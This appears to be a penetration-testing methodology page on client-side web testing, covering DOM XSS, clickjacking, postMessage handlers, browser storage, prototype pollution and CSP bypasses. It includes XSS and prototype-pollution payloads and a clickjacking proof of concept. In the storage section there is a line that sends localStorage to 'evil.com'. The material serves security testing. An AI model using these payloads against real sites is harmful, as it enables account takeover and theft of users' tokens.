---
title: "Phase 9 - Client-Side Testing"
tags:
  - methodology
  - dom-xss
  - clickjacking
  - postmessage
  - csp
  - prototype-pollution
phase: 9
created: 2026-05-27
status: active
---

# Phase 9 - Client-Side Testing

## Purpose

Client-side vulnerabilities exploit the browser rather than the server. This includes DOM-based XSS, clickjacking, postMessage abuse, prototype pollution, and insecure use of browser storage. These are often overlooked but can lead to account takeover and data theft.


## 9.1 DOM-Based XSS

DOM XSS occurs when JavaScript reads attacker-controlled data and writes it to the DOM without sanitization.

### Common Sources (attacker-controlled input)

```javascript
document.URL;
document.location;
document.location.href;
document.location.search;
document.location.hash;
document.referrer;
window.name;
document.cookie;
localStorage.getItem();
sessionStorage.getItem();
```

### Common Sinks (dangerous functions)

```javascript
document.write();
document.writeln();
innerHTML;
outerHTML;
insertAdjacentHTML();
eval();
setTimeout() / setInterval(); // with string argument
location.href = location.assign();
location.replace();
```

### Testing

```bash
# Test URL fragment (hash) - not sent to server, often unfiltered
https://target.com/page#<img src=x onerror=alert(1)>
https://target.com/page#<script>alert(1)</script>
https://target.com/search?q=<img src=x onerror=alert(1)>

# Use DOM Invader (Burp Suite built-in)
# Automatically identifies DOM XSS sources and sinks

# Manual: search JS files for dangerous sinks
grep -r "innerHTML\|document.write\|eval(" *.js
grep -r "location.hash\|location.search" *.js
```


## 9.2 Clickjacking

Clickjacking tricks users into clicking on invisible elements by overlaying the target site in an iframe.

```bash
# Check for X-Frame-Options header
curl -I https://target.com | grep -i "x-frame-options\|content-security-policy"

# X-Frame-Options: DENY or SAMEORIGIN → protected
# Missing header → potentially vulnerable
```

**PoC:**

```html
<html>
  <head>
    <style>
      iframe {
        position: absolute;
        width: 500px;
        height: 500px;
        opacity: 0.0001;
        z-index: 2;
      }
      button {
        position: absolute;
        top: 300px;
        left: 200px;
        z-index: 1;
      }
    </style>
  </head>
  <body>
    <button>Click here to win a prize!</button>
    <iframe src="https://target.com/account/delete"></iframe>
  </body>
</html>
```

**Checklist:**

```
[ ] X-Frame-Options header present?
[ ] CSP frame-ancestors directive present?
[ ] Sensitive actions (delete account, change email) protected?
[ ] Can clickjacking be chained with CSRF for higher impact?
```


## 9.3 postMessage Vulnerabilities

`postMessage` allows cross-origin communication between windows/iframes. Misconfigured handlers can lead to XSS or data theft.

```javascript
// Vulnerable handler (no origin check):
window.addEventListener("message", function (e) {
  document.getElementById("output").innerHTML = e.data; // XSS!
});

// Attack: open target in iframe, send malicious message
var iframe = document.createElement("iframe");
iframe.src = "https://target.com/page";
document.body.appendChild(iframe);
iframe.onload = function () {
  iframe.contentWindow.postMessage("<img src=x onerror=alert(1)>", "*");
};
```

**Testing:**

```javascript
// Search JS files for postMessage handlers
grep -r "addEventListener.*message\|postMessage" *.js

// Check if origin is validated:
// GOOD: if (event.origin !== 'https://trusted.com') return;
// BAD: no origin check, or: if (event.origin.includes('target.com'))
```


## 9.4 Browser Storage Security

```javascript
// Check localStorage and sessionStorage for sensitive data
// In browser console:
Object.keys(localStorage).forEach((k) =>
  console.log(k, localStorage.getItem(k)),
);
Object.keys(sessionStorage).forEach((k) =>
  console.log(k, sessionStorage.getItem(k)),
);

// Look for: tokens, user IDs, PII, API keys
// If XSS is found, these can be exfiltrated:
fetch("https://evil.com/steal?data=" + btoa(JSON.stringify(localStorage)));
```

**Checklist:**

```
[ ] Sensitive tokens stored in localStorage? (accessible via XSS)
[ ] Sensitive data in sessionStorage?
[ ] Sensitive data in cookies without HttpOnly? (accessible via XSS)
[ ] Sensitive data in URL parameters? (logged in server logs, Referer header)
```


## 9.5 Prototype Pollution

Prototype pollution allows attackers to inject properties into JavaScript object prototypes, potentially leading to XSS or logic bypass.

```javascript
// Detection: look for merge/clone functions that use user input
// Common vulnerable patterns:
function merge(target, source) {
  for (let key in source) {
    target[key] = source[key];  // Vulnerable if key = "__proto__"
  }
}

// Attack payload in URL:
?__proto__[isAdmin]=true
?constructor[prototype][isAdmin]=true

// In JSON body:
{"__proto__": {"isAdmin": true}}
{"constructor": {"prototype": {"isAdmin": true}}}

// Test with:
?__proto__[test]=polluted
// Then check: ({}).test === 'polluted'
```


## 9.6 Content Security Policy (CSP) Analysis

```bash
# Check CSP header
curl -I https://target.com | grep -i "content-security-policy"

# Analyze CSP for weaknesses
# Use: https://csp-evaluator.withgoogle.com/

# Common CSP bypasses:
# 1. unsafe-inline present → XSS possible
# 2. unsafe-eval present → eval-based XSS possible
# 3. Wildcard source: script-src * → any domain allowed
# 4. Trusted CDN with user content: script-src cdn.jsdelivr.net
#    → upload malicious JS to CDN, load from there
# 5. JSONP endpoint on whitelisted domain
#    → use JSONP callback for XSS
```


## 9.7 Sensitive Data in Client-Side Code

> Source: Jamie O'Hare Abertay Web App Hacking Lab

JavaScript sent to the browser is fully readable — minification and obfuscation slow an attacker down but never stop them. Client-side authentication is not authentication — it is presentation. Any secret in JS is public.

**Browser DevTools → Sources → Search (Ctrl+Shift+F)** scans all loaded scripts instantly.

Sensitive logic (auth checks, licence validation, role enforcement) must always run server-side. Even a server-side check over HTTP can be intercepted — use TLS and verify on the server, every time.

```bash
# Search JavaScript files for secrets
grep -r "api_key\|apiKey\|secret\|password\|token\|auth" *.js
grep -r "AWS_\|GOOGLE_\|STRIPE_\|TWILIO_" *.js

# Check HTML source for comments
curl https://target.com | grep -i "<!--"

# Check for exposed environment variables
# Next.js: NEXT_PUBLIC_ variables are exposed to client
# React: REACT_APP_ variables are exposed to client
```


## 9.8 Response Manipulation

> Source: Jamie O'Hare Abertay Web App Hacking Lab

Authentication decisions must be enforced server-side — a client that trusts its own received data can always be manipulated. This is common in SPAs where the API response drives UI state without server-side session enforcement.

**Testing with Burp Suite:**
1. Proxy → Options → Enable "Intercept Server Responses"
2. Submit the login form
3. When the response is captured, modify the JSON body (e.g. change `{"success": false}` to `{"success": true}`)
4. Forward it to the browser

**Key points:**
- HTTP 200 does not mean success: status codes and body fields are independent — never use a body field as the sole access gate
- The fix: authenticate with a server-issued session token or JWT, not a success flag; the server must validate state on every protected request
- Burp Suite's response interception is a core skill for web security testing


## 9.9 Client-Side Testing Checklist

```
[ ] Tested DOM-based XSS (URL hash, search params, referrer)
[ ] Used DOM Invader for automated sink detection
[ ] Checked X-Frame-Options / CSP frame-ancestors (clickjacking)
[ ] Tested postMessage handlers for missing origin validation
[ ] Checked localStorage/sessionStorage for sensitive data
[ ] Analyzed CSP for bypasses
[ ] Searched JS files for hardcoded secrets
[ ] Tested for prototype pollution
[ ] Checked HTML source for developer comments
[ ] Tested browser extension attack surface (if applicable)
```

> **AI Tip:** Paste a JavaScript file into an AI and ask: _"Identify any security vulnerabilities in this JavaScript code, focusing on DOM XSS sinks, insecure postMessage handlers, and hardcoded secrets."_


## Decision Points

| Finding                          | Next Action                                                   |
| -------------------------------- | ------------------------------------------------------------- |
| DOM XSS found                    | Check what data is accessible (cookies, localStorage, tokens) |
| No X-Frame-Options               | Build clickjacking PoC on sensitive action                    |
| postMessage without origin check | Test for XSS or data theft via malicious message              |
| Sensitive token in localStorage  | Chain with XSS for account takeover                           |
| Weak CSP                         | Find bypass (JSONP, CDN upload, unsafe-inline)                |

→ Proceed to **[Phase 10 - Business Logic Testing](./10-business-logic.md)**
